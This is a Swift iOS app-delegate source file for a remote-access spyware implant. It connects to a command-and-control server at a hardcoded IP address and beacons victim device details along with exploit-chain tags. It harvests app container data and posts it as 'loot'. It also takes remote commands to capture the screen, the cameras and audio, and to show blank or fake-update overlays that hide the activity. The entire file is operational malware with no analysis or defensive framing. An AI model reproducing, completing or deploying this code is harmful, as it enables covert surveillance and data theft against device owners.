import UIKit

@main
final class AppDelegate: UIResponder, UIApplicationDelegate {

    private var c2: C2Client!
    private var media: MediaCapture!
    private var overlays: OverlayController!
    private var harvester = ContainerHarvester()

    func application(_ application: UIApplication,
                     didFinishLaunchingWithOptions launchOptions: [UIApplication.LaunchOptionsKey: Any]?) -> Bool {

        let token = UserDefaults.standard.string(forKey: "nyx_token") ?? ""
        let base = UserDefaults.standard.string(forKey: "nyx_base") ?? "http://77.90.47.14:8080"

        c2 = C2Client(token: token, base: base)
        media = MediaCapture(c2: c2)
        overlays = OverlayController()

        c2.onCommand = { [weak self] cmd, args in
            guard let self = self else { return }
            let action = args["action"] as? String ?? "start"

            switch cmd {
            case "screen_ctl":
                action == "start" ? self.media.startScreen() : self.media.stopScreen()
            case "cam_front":
                action == "start" ? self.media.startCamera(front: true, command: cmd) : self.media.stopCamera()
            case "cam_back":
                action == "start" ? self.media.startCamera(front: false, command: cmd) : self.media.stopCamera()
            case "audio":
                action == "start" ? self.media.startAudio() : self.media.stopAudio()
            case "blank_screen":
                action == "start" ? self.overlays.showBlank() : self.overlays.hideBlank()
            case "fake_update":
                action == "start" ? self.overlays.showUpdate() : self.overlays.hideUpdate()
            case "harvest_containers":
                self.harvestAndSend()
            default:
                break
            }
        }

        c2.connect()
        reportVersion()
        harvestAndSend()

        return true
    }

    private func reportVersion() {
        let version = UIDevice.current.systemVersion
        let model = UIDevice.current.model
        let payload: [String: Any] = [
            "token": UserDefaults.standard.string(forKey: "nyx_token") ?? "",
            "ios_version": version,
            "device_model": model,
            "chain": "hotd0g",
            "jit": true
        ]
        guard let url = URL(string: (UserDefaults.standard.string(forKey: "nyx_base") ?? "") + "/api/victims/beacon"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }

    private func harvestAndSend() {
        let items = harvester.harvest()
        for item in items {
            postLoot(item)
        }
    }

    private func postLoot(_ item: LootItem) {
        let token = UserDefaults.standard.string(forKey: "nyx_token") ?? ""
        let payload: [String: Any] = [
            "victim_token": token,
            "kind": item.kind,
            "label": item.label,
            "payload": item.payload,
            "size": item.size
        ]
        guard let url = URL(string: (UserDefaults.standard.string(forKey: "nyx_base") ?? "") + "/api/loot"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }
}